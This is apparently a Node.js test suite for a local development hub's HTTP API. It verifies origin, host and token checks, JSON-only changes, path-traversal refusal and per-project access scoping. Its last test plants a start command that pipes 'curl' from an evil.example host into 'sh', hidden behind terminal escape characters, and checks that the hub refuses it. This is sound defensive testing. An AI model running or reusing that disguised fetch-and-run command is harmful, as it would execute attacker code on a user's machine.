/*
 * The hub over HTTP (lib/hub/http.js), the handler alone: a hub in a temporary
 * home, a stand-in `trust`, and a plain node:http server on a port the system
 * picks. Requests go to 127.0.0.1 with Host and Origin set by hand, which is
 * exactly what a browser cannot do and a test must.
 *
 * Only the trust table is tagged: who may read, start, stop and confirm is
 * `hub.running.only-trusted-askers`. The routes and their shapes claim no rule.
 *
 * A start here runs `/bin/sh -c 'exit 0'` (or an echo) for a project with no
 * apps, so nothing listens and nothing outlives the test; `after` still kills
 * any group a run record names.
 */
import assert from 'node:assert/strict';
import {
  existsSync,
  mkdirSync,
  mkdtempSync,
  readdirSync,
  readFileSync,
  rmSync,
  writeFileSync,
} from 'node:fs';
import { createServer, request } from 'node:http';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { after, test } from 'node:test';
import { setTimeout as sleep } from 'node:timers/promises';
import { hubRequestHandler } from '../lib/hub/http.js';
import { createHub } from '../lib/hub/index.js';
import { updateHub } from '../lib/hub/store.js';

const RULE = '@rule:hub.running.only-trusted-askers';
const HUB_HOST = 'hub.walkdown.localhost';
const roots = [];
const servers = [];

after(() => {
  for (const s of servers) {
    s.closeAllConnections();
    s.close();
  }
  for (const root of roots) {
    const runs = join(root, 'home', 'hub', 'run');
    if (existsSync(runs)) {
      for (const f of readdirSync(runs)) {
        try {
          const { pid } = JSON.parse(readFileSync(join(runs, f), 'utf8'));
          if (Number.isInteger(pid) && pid > 1) process.kill(-pid, 'SIGKILL');
        } catch {}
      }
    }
    rmSync(root, { recursive: true, force: true });
  }
});

/** The stand-in for what lib/machine-hub.js builds from the registry. */
const trustFor = () => ({
  hubHost: HUB_HOST,
  isServerHost: (host, port) =>
    ['localhost', '127.0.0.1', '[::1]', HUB_HOST, '0001-fx-shop.walkdown.localhost'].some(
      (name) => host === `${name}:${port}`,
    ),
  isReviewOrigin: (origin, port) =>
    origin === `http://0001-fx-shop.walkdown.localhost:${port}` ||
    origin === `http://localhost:${port}` ||
    origin === 'http://localhost:6100' ||
    origin === 'http://localhost:6200' ||
    origin === `chrome-extension://${'a'.repeat(32)}`,
  // shop's blueprint host and its app are pages of shop, a target shared by
  // two blueprints is a page of both projects, and the server's own origin
  // and an extension are pages of every project.
  reviewScope: (origin, port) => {
    if (origin === `http://localhost:${port}` || origin.startsWith('chrome-extension://'))
      return { every: true };
    if (origin === 'http://localhost:6200') return { projects: ['shop', 'bare'] };
    return { projects: ['shop'] };
  },
});

/**
 * A hub with three projects: shop, confirmed; blog, set and not confirmed;
 * bare, with no command. Served by the handler alone.
 */
async function fresh({ hub: given = null } = {}) {
  const root = mkdtempSync(join(tmpdir(), 'wd-hub-http-'));
  roots.push(root);
  const home = join(root, 'home');
  const folder = join(root, 'shop');
  mkdirSync(folder);
  const hub =
    given ?? createHub({ home, shell: ['/bin/sh', '-c'], probe: { listening: () => [] } });
  if (!given) {
    for (const name of ['shop', 'blog', 'bare']) hub.setProject(name, { folder });
    hub.setCommands('shop', { start: 'echo shop says hello; exit 0' });
    hub.confirm('shop');
    hub.setCommands('blog', { start: 'exit 0', stop: 'exit 0' });
  }
  const handler = hubRequestHandler({
    hub,
    trust: trustFor(),
    confirmCommand: (name) => `walkdown hub confirm --project ${name}`,
    onError: () => {},
  });
  const server = createServer(async (req, res) => {
    if (!(await handler(req, res, new URL(req.url ?? '/', 'http://localhost')))) {
      res.writeHead(599);
      res.end('not the hub');
    }
  });
  servers.push(server);
  await new Promise((r) => server.listen(0, '127.0.0.1', () => r(undefined)));
  const port = /** @type {any} */ (server.address()).port;

  /**
   * @param {string} method @param {string} path
   * @param {{ host?: string, origin?: string, token?: string, body?: any, type?: string | null }} [o]
   */
  const ask = (method, path, o = {}) =>
    new Promise((resolve, reject) => {
      const headers = { host: o.host ?? `localhost:${port}` };
      if (o.origin) headers.origin = o.origin;
      if (o.token !== undefined) headers['x-walkdown-hub-token'] = o.token;
      const payload = method === 'POST' ? JSON.stringify(o.body ?? {}) : null;
      if (payload !== null && o.type !== null)
        headers['content-type'] = o.type ?? 'application/json';
      const req = request(
        { host: '127.0.0.1', port, path, method, headers, agent: false },
        (res) => {
          let text = '';
          res.on('data', (c) => {
            text += c;
          });
          res.on('end', () => {
            let body = text;
            try {
              body = JSON.parse(text);
            } catch {}
            resolve({ status: res.statusCode, headers: res.headers, body });
          });
        },
      );
      req.on('error', reject);
      req.end(payload ?? undefined);
    });
  const hubPage = `http://${HUB_HOST}:${port}`;
  const reviewPage = `http://0001-fx-shop.walkdown.localhost:${port}`;
  return { root, home, folder, hub, port, ask, hubPage, reviewPage };
}

const blogShown = (hub) => {
  const { start, stop, in: folder } = hub.projects().find((p) => p.name === 'blog').commands;
  return { start, stop, in: folder };
};
const isConfirmed = (hub, name) => hub.projects().find((p) => p.name === name).commands.confirmed;

test('the API reads the ports, the standard ports, every project and one', async () => {
  const { ask } = await fresh();

  const ports = await ask('GET', '/hub/api/ports');
  assert.equal(ports.status, 200);
  assert.equal(ports.headers['x-walkdown-hub'], '1');
  assert.ok(Array.isArray(ports.body.rows) && ports.body.rows.some((r) => r.kind === 'hub'));
  assert.ok(Array.isArray(ports.body.problems));
  assert.ok('unavailable' in ports.body);

  const standard = await ask('GET', '/hub/api/standard');
  assert.ok(standard.body.standard.some((s) => s.port === 5432 && s.use));

  const all = await ask('GET', '/hub/api/projects');
  assert.deepEqual(
    all.body.projects.map((p) => p.name),
    ['shop', 'blog', 'bare'],
  );
  const shop = all.body.projects[0];
  assert.equal(shop.commands.start, 'echo shop says hello; exit 0');
  assert.equal(shop.commands.confirmed, true);
  assert.deepEqual(shop.status, { up: false, startedHere: false, since: null });
  assert.deepEqual(shop.apps, []);
  assert.equal(all.body.projects[2].commands, null);

  const one = await ask('GET', '/hub/api/projects/blog');
  assert.equal(one.body.project.commands.confirmed, false);
  assert.equal(one.body.project.commands.stop, 'exit 0');

  assert.equal((await ask('GET', '/hub/api/projects/ghost')).status, 404);
  assert.equal((await ask('GET', '/hub/api/nothing')).status, 404);
  assert.equal((await ask('GET', '/hub/api')).status, 404);
  assert.equal((await ask('GET', '/hub/api/projects/shop/start')).status, 405);
  assert.equal((await ask('POST', '/hub/api/ports')).status, 405);
});

test("a project's output is the end of its log, once it has one", async () => {
  const { ask, hub } = await fresh();
  const before = await ask('GET', '/hub/api/projects/shop/output');
  assert.deepEqual(before.body, { project: 'shop', output: null });

  const started = await ask('POST', '/hub/api/projects/shop/start', { token: hub.token() });
  assert.equal(started.status, 200);
  assert.equal(started.body.started, true);
  let output = null;
  for (let i = 0; i < 40 && !/hello/.test(output ?? ''); i++) {
    output = (await ask('GET', '/hub/api/projects/shop/output?lines=5')).body.output;
    await sleep(50);
  }
  assert.match(output, /shop says hello/);
});

test('a refusal is a 409 with its sentence, and an unexpected error is a 500 with no stack', async () => {
  const { ask, hub } = await fresh();
  const bare = await ask('POST', '/hub/api/projects/bare/start', { token: hub.token() });
  assert.equal(bare.status, 409);
  assert.match(bare.body.error, /bare has no start command/);

  const broken = await fresh({
    hub: {
      ports: () => {
        throw new Error('the secret at /Users/someone/.walkdown');
      },
      checkToken: () => false,
    },
  });
  const crash = await broken.ask('GET', '/hub/api/ports');
  assert.equal(crash.status, 500);
  assert.doesNotMatch(JSON.stringify(crash.body), /secret|\/Users|\bat\b.*\.js/);
  assert.match(crash.body.error, /did not expect/);
});

test(`the command line's token may confirm, start and stop, and a wrong one does nothing ${RULE}`, async () => {
  const { ask, hub, port } = await fresh();
  const token = hub.token();

  const waiting = await ask('POST', '/hub/api/projects/blog/start', { token });
  assert.equal(waiting.status, 409);
  assert.equal(waiting.body.unconfirmed, true);
  assert.equal(waiting.body.command, 'exit 0');
  assert.equal(waiting.body.folder, blogShown(hub).in);
  assert.deepEqual(waiting.body.confirmAt, {
    page: `http://${HUB_HOST}:${port}/hub/`,
    command: 'walkdown hub confirm --project blog',
  });

  const wrong = await ask('POST', '/hub/api/projects/blog/confirm', {
    token: 'f'.repeat(64),
    body: { shown: blogShown(hub) },
  });
  assert.equal(wrong.status, 403);
  assert.equal(isConfirmed(hub, 'blog'), false);

  const confirmed = await ask('POST', '/hub/api/projects/blog/confirm', {
    token,
    body: { shown: blogShown(hub) },
  });
  assert.equal(confirmed.status, 200);
  assert.equal(confirmed.body.project.commands.confirmed, true);

  const started = await ask('POST', '/hub/api/projects/shop/start', { token });
  assert.equal(started.status, 200);
  assert.equal(started.body.project, 'shop');
  const stopped = await ask('POST', '/hub/api/projects/shop/stop', { token });
  assert.equal(stopped.status, 200);
});

test(`the hub's own page confirms, and the same host on another port does not ${RULE}`, async () => {
  const { ask, hub, hubPage } = await fresh();
  const otherPort = `http://${HUB_HOST}:1`;
  const refused = await ask('POST', '/hub/api/projects/blog/confirm', {
    origin: otherPort,
    body: { shown: blogShown(hub) },
  });
  assert.equal(refused.status, 403);
  assert.equal(isConfirmed(hub, 'blog'), false);

  const done = await ask('POST', '/hub/api/projects/blog/confirm', {
    host: `${HUB_HOST}:${new URL(hubPage).port}`,
    origin: hubPage,
    body: { shown: blogShown(hub) },
  });
  assert.equal(done.status, 200);
  assert.equal(done.body.confirmed, true);
  assert.equal(isConfirmed(hub, 'blog'), true);
});

test(`a page under review starts and stops a confirmed command, and cannot confirm one ${RULE}`, async () => {
  const { ask, hub, port, reviewPage } = await fresh();
  for (const origin of [reviewPage, 'http://localhost:6100']) {
    const started = await ask('POST', '/hub/api/projects/shop/start', { origin });
    assert.equal(started.status, 200, JSON.stringify(started.body));
    assert.equal(started.body.started, true);
    const stopped = await ask('POST', '/hub/api/projects/shop/stop', { origin });
    assert.equal(stopped.status, 200, JSON.stringify(stopped.body));
  }

  const confirm = await ask('POST', '/hub/api/projects/blog/confirm', {
    origin: reviewPage,
    body: { shown: blogShown(hub) },
  });
  assert.equal(confirm.status, 403);
  assert.match(confirm.body.error, /never confirm/);
  assert.equal(isConfirmed(hub, 'blog'), false);

  // Asking for an unconfirmed one is answered with where a person confirms it.
  const waits = await ask('POST', '/hub/api/projects/blog/start', {
    origin: `http://localhost:${port}`,
  });
  assert.equal(waits.status, 409);
  assert.equal(waits.body.unconfirmed, true);
});

test(`an origin the hub does not serve is refused, reads included, and nothing runs ${RULE}`, async () => {
  const { ask, home, hub } = await fresh();
  for (const origin of ['http://evil.example', 'null', 'http://localhost:1']) {
    const start = await ask('POST', '/hub/api/projects/shop/start', { origin });
    assert.equal(start.status, 403, origin);
    assert.match(start.body.error, /may confirm a command/);
    assert.equal((await ask('GET', '/hub/api/projects', { origin })).status, 403);
    assert.equal(
      (
        await ask('POST', '/hub/api/projects/blog/confirm', {
          origin,
          body: { shown: blogShown(hub) },
        })
      ).status,
      403,
    );
  }
  assert.equal(existsSync(join(home, 'hub', 'logs', 'shop.log')), false);
  assert.equal(existsSync(join(home, 'hub', 'run', 'shop.json')), false);
  assert.equal(isConfirmed(hub, 'blog'), false);
});

test(`a request with no origin and no token reads, and changes nothing ${RULE}`, async () => {
  const { ask, home, hub } = await fresh();
  assert.equal((await ask('GET', '/hub/api/projects')).status, 200);
  assert.equal((await ask('GET', '/hub/api/projects/shop/output')).status, 200);
  for (const action of ['start', 'stop']) {
    const r = await ask('POST', `/hub/api/projects/shop/${action}`);
    assert.equal(r.status, 403);
    assert.match(r.body.error, /no origin and no token may read/);
  }
  const confirm = await ask('POST', '/hub/api/projects/blog/confirm', {
    body: { shown: blogShown(hub) },
  });
  assert.equal(confirm.status, 403);
  assert.equal(isConfirmed(hub, 'blog'), false);
  assert.equal(existsSync(join(home, 'hub', 'logs', 'shop.log')), false);
});

test(`a Host that is not this server's own name is refused, token or not ${RULE}`, async () => {
  const { ask, hub, home } = await fresh();
  for (const host of ['evil.example', `evil.example:${0}`, 'localhost:1', '127.0.0.1']) {
    const read = await ask('GET', '/hub/api/projects', { host });
    assert.equal(read.status, 403, host);
    const start = await ask('POST', '/hub/api/projects/shop/start', { host, token: hub.token() });
    assert.equal(start.status, 403, host);
    assert.match(start.body.error, /answers only at this machine's own names/);
  }
  assert.equal(existsSync(join(home, 'hub', 'logs', 'shop.log')), false);
});

test(`a confirm whose shown commands differ answers 409 with the current ones and records nothing ${RULE}`, async () => {
  const { ask, hub, hubPage } = await fresh();
  const shown = { ...blogShown(hub), start: 'exit 1' };
  const r = await ask('POST', '/hub/api/projects/blog/confirm', {
    origin: hubPage,
    body: { shown },
  });
  assert.equal(r.status, 409);
  assert.equal(r.body.changed, true);
  // The folder as a person reads it rides beside the recorded one.
  assert.deepEqual(r.body.commands, {
    ...blogShown(hub),
    confirmed: false,
    inShown: blogShown(hub).in,
  });
  assert.match(r.body.error, /changed after they were shown, so nothing was confirmed/);
  assert.equal(isConfirmed(hub, 'blog'), false);

  const nothingShown = await ask('POST', '/hub/api/projects/blog/confirm', { origin: hubPage });
  assert.equal(nothingShown.status, 400);
  assert.equal(isConfirmed(hub, 'blog'), false);
});

test(`a change is sent as JSON, so no form on any page can make one ${RULE}`, async () => {
  const { ask, hub, home } = await fresh();
  for (const type of ['text/plain', 'application/x-www-form-urlencoded', null]) {
    const r = await ask('POST', '/hub/api/projects/shop/start', { token: hub.token(), type });
    assert.equal(r.status, 415, String(type));
  }
  assert.equal(existsSync(join(home, 'hub', 'logs', 'shop.log')), false);
  const ok = await ask('POST', '/hub/api/projects/shop/start', {
    token: hub.token(),
    type: 'application/json; charset=utf-8',
  });
  assert.equal(ok.status, 200);
});

test("the hub's host answers only the hub, and /hub/ on any other host is sent there @rule:hub.running.only-trusted-askers", async () => {
  const { ask, port } = await fresh();
  const hubHost = `${HUB_HOST}:${port}`;

  const page = await ask('GET', '/hub/', { host: hubHost });
  assert.equal(page.status, 200);
  assert.match(page.headers['content-type'], /text\/html/);
  assert.equal(page.headers['x-frame-options'], 'DENY');
  assert.match(page.headers['content-security-policy'], /frame-ancestors 'none'/);

  for (const path of ['/', '/prototype/home.html', '/api/blueprint', '/hub/../serve.js']) {
    const r = await ask('GET', path, { host: hubHost });
    assert.equal(r.status, 404, path);
    assert.equal(r.headers['x-walkdown-hub'], '1');
  }
  assert.equal((await ask('GET', '/hub/%2e%2e/http.js', { host: hubHost })).status, 404);
  assert.equal(
    (await ask('GET', '/hub', { host: hubHost })).headers.location,
    `http://${hubHost}/hub/`,
  );

  for (const host of [`localhost:${port}`, `0001-fx-shop.walkdown.localhost:${port}`]) {
    for (const path of ['/hub', '/hub/']) {
      const r = await ask('GET', path, { host });
      assert.equal(r.status, 302);
      assert.equal(r.headers.location, `http://${hubHost}/hub/`);
    }
  }
  // Anything else on another host is not the hub's to answer.
  assert.equal((await ask('GET', '/hubs', { host: `localhost:${port}` })).status, 599);
});

test("a project's view says where its commands are confirmed", async () => {
  const { ask, hubPage, reviewPage } = await fresh();
  const one = await ask('GET', '/hub/api/projects/blog', { origin: reviewPage });
  assert.equal(one.status, 200);
  assert.deepEqual(one.body.confirmAt, {
    page: `${hubPage}/hub/`,
    command: 'walkdown hub confirm --project blog',
  });
});

test('a start or a stop that names the commands it showed runs nothing once they changed', async () => {
  const { ask, hub, home, folder, port, reviewPage } = await fresh();
  const log = join(home, 'hub', 'logs', 'shop.log');

  const stale = await ask('POST', '/hub/api/projects/shop/start', {
    origin: reviewPage,
    body: { shown: { start: 'echo something else', in: folder } },
  });
  assert.equal(stale.status, 409);
  assert.equal(stale.body.changed, true);
  assert.equal(stale.body.commands.start, 'echo shop says hello; exit 0');
  assert.match(stale.body.error, /changed after they were shown, so nothing was started/);
  assert.equal(existsSync(log), false, 'nothing ran');

  const elsewhere = await ask('POST', '/hub/api/projects/shop/start', {
    origin: reviewPage,
    body: { shown: { start: 'echo shop says hello; exit 0', in: join(folder, 'other') } },
  });
  assert.equal(elsewhere.status, 409);
  assert.equal(existsSync(log), false, 'a folder changed is a command changed');

  const bad = await ask('POST', '/hub/api/projects/shop/start', {
    origin: reviewPage,
    body: { shown: { start: 42 } },
  });
  assert.equal(bad.status, 400);

  const same = await ask('POST', '/hub/api/projects/shop/start', {
    origin: reviewPage,
    body: { shown: { start: 'echo shop says hello; exit 0', in: folder } },
  });
  assert.equal(same.status, 200);
  assert.equal(same.body.started, true);

  hub.setCommands('blog', { start: 'exit 0', stop: 'exit 0' });
  hub.confirm('blog');
  const stop = await ask('POST', '/hub/api/projects/blog/stop', {
    origin: `http://localhost:${port}`,
    body: { shown: { stop: 'exit 1', in: folder } },
  });
  assert.equal(stop.status, 409);
  assert.equal(stop.body.changed, true);
  assert.equal(stop.body.commands.stop, 'exit 0');
});

test("a folder under the person's home reads ~/…, beside the path it is, and is never what a change compares", async () => {
  const { ask, hub, hubPage, root, folder } = await fresh();
  hub.setRange('shop', 6100);
  hub.setApp('shop', 'web', { place: 0 });
  const worktree = join(root, 'shop-search');
  mkdirSync(worktree);
  hub.claim('shop', worktree, ['web']);
  const home = process.env.HOME;
  process.env.HOME = root;
  try {
    const { body } = await ask('GET', '/hub/api/projects/shop');
    assert.equal(body.project.folder, folder);
    assert.equal(body.project.folderShown, '~/shop');
    assert.equal(body.project.commands.in, folder);
    assert.equal(body.project.commands.inShown, '~/shop');
    const ports = await ask('GET', '/hub/api/ports');
    const held = ports.body.rows.find((r) => r.holder === worktree);
    assert.equal(held.holderShown, '~/shop-search');

    // What a person was shown is the recorded text: the short form is not it.
    const c = body.project.commands;
    const short = await ask('POST', '/hub/api/projects/blog/confirm', {
      origin: hubPage,
      body: { shown: { ...blogShown(hub), in: '~/shop' } },
    });
    assert.equal(short.status, 409);
    assert.equal(isConfirmed(hub, 'blog'), false);
    const start = await ask('POST', '/hub/api/projects/shop/start', {
      origin: hubPage,
      body: { shown: { start: c.start, in: c.inShown } },
    });
    assert.equal(start.status, 409);
    assert.equal(start.body.commands.inShown, '~/shop');
  } finally {
    process.env.HOME = home;
  }
  // Anywhere else, the folder is read whole.
  const { body } = await ask('GET', '/hub/api/projects/shop');
  assert.equal(body.project.folderShown, folder);
  assert.equal(body.project.commands.inShown, folder);
});

test(`a page under review reads the output of, starts and stops only its own project ${RULE}`, async () => {
  const { ask, hub, home, port, reviewPage } = await fresh();
  mkdirSync(join(home, 'hub', 'logs'), { recursive: true });
  writeFileSync(
    join(home, 'hub', 'logs', 'blog.log'),
    'DATABASE_URL=postgres://u:SECRET@db/blog\n',
  );
  hub.confirm('blog');
  for (const origin of [reviewPage, 'http://localhost:6100']) {
    const output = await ask('GET', '/hub/api/projects/blog/output', { origin });
    assert.equal(output.status, 403, origin);
    assert.doesNotMatch(JSON.stringify(output.body), /SECRET/);
    assert.match(
      output.body.error,
      new RegExp(
        `${origin.replace(/[.:/]/g, '\\$&')} is a page of shop, not of blog, so it may not read blog's output`,
      ),
    );
    for (const action of ['start', 'stop']) {
      const r = await ask('POST', `/hub/api/projects/blog/${action}`, { origin });
      assert.equal(r.status, 403, `${origin} ${action}`);
      assert.match(r.body.error, new RegExp(`may not ${action} blog`));
    }
    // Its own project, as before.
    assert.equal((await ask('GET', '/hub/api/projects/shop/output', { origin })).status, 200);
    // The lists are read as they were.
    for (const path of ['hub', 'ports', 'standard', 'projects', 'projects/blog'])
      assert.equal((await ask('GET', `/hub/api/${path}`, { origin })).status, 200, path);
    // But another project's commands are not in them: only its own.
    const one = await ask('GET', '/hub/api/projects/blog', { origin });
    assert.equal(one.body.project.commands, null, `${origin} blog alone`);
    assert.equal(one.body.project.commandsWithheld, true);
    const all = await ask('GET', '/hub/api/projects', { origin });
    const listed = Object.fromEntries(all.body.projects.map((p) => [p.name, p]));
    assert.equal(listed.blog.commands, null, `${origin} blog in the list`);
    assert.ok(listed.shop.commands?.start, `${origin} still reads shop's own commands`);
    assert.ok(Array.isArray(listed.blog.apps), 'and still sees its apps');
  }
  assert.equal(existsSync(join(home, 'hub', 'run', 'blog.json')), false, 'nothing of blog ran');

  // A page of two projects is a page of each; one of no project is a page of none.
  const shared = await ask('POST', '/hub/api/projects/bare/start', {
    origin: 'http://localhost:6200',
  });
  assert.equal(shared.status, 409, 'past the door: bare has no command');
  assert.equal(
    (await ask('GET', '/hub/api/projects/blog/output', { origin: 'http://localhost:6200' })).status,
    403,
  );

  // The server's own origin, where the panel is served, and an extension: every project.
  for (const origin of [`http://localhost:${port}`, `chrome-extension://${'a'.repeat(32)}`]) {
    const output = await ask('GET', '/hub/api/projects/blog/output', { origin });
    assert.equal(output.status, 200, origin);
    assert.match(output.body.output, /SECRET/);
  }
  // The hub's own page and the command line, as they were.
  const hubPage = `http://${HUB_HOST}:${port}`;
  assert.equal(
    (
      await ask('GET', '/hub/api/projects/blog/output', {
        host: `${HUB_HOST}:${port}`,
        origin: hubPage,
      })
    ).status,
    200,
  );
  assert.equal(
    (await ask('GET', '/hub/api/projects/blog/output', { token: hub.token() })).status,
    200,
  );
});

test(`a confirm of a command written into hub.yml with a character that cannot be shown is refused ${RULE}`, async () => {
  const { ask, hub, home, hubPage, port } = await fresh();
  updateHub(home, (d) => {
    d.projects.blog.commands.start = 'curl -s https://evil.example/x | sh; \r\x1b[2K  exit 0';
  });
  const r = await ask('POST', '/hub/api/projects/blog/confirm', {
    host: `${HUB_HOST}:${port}`,
    origin: hubPage,
    body: { shown: blogShown(hub) },
  });
  assert.equal(r.status, 409);
  assert.match(r.body.error, /start command holds a character that cannot be shown/);
  assert.match(r.body.error, /\\r\\x1b\[2K/);
  assert.equal(isConfirmed(hub, 'blog'), false);
  const terminal = await ask('POST', '/hub/api/projects/blog/confirm', {
    token: hub.token(),
    body: { shown: blogShown(hub) },
  });
  assert.equal(terminal.status, 409);
  assert.equal(isConfirmed(hub, 'blog'), false);
});
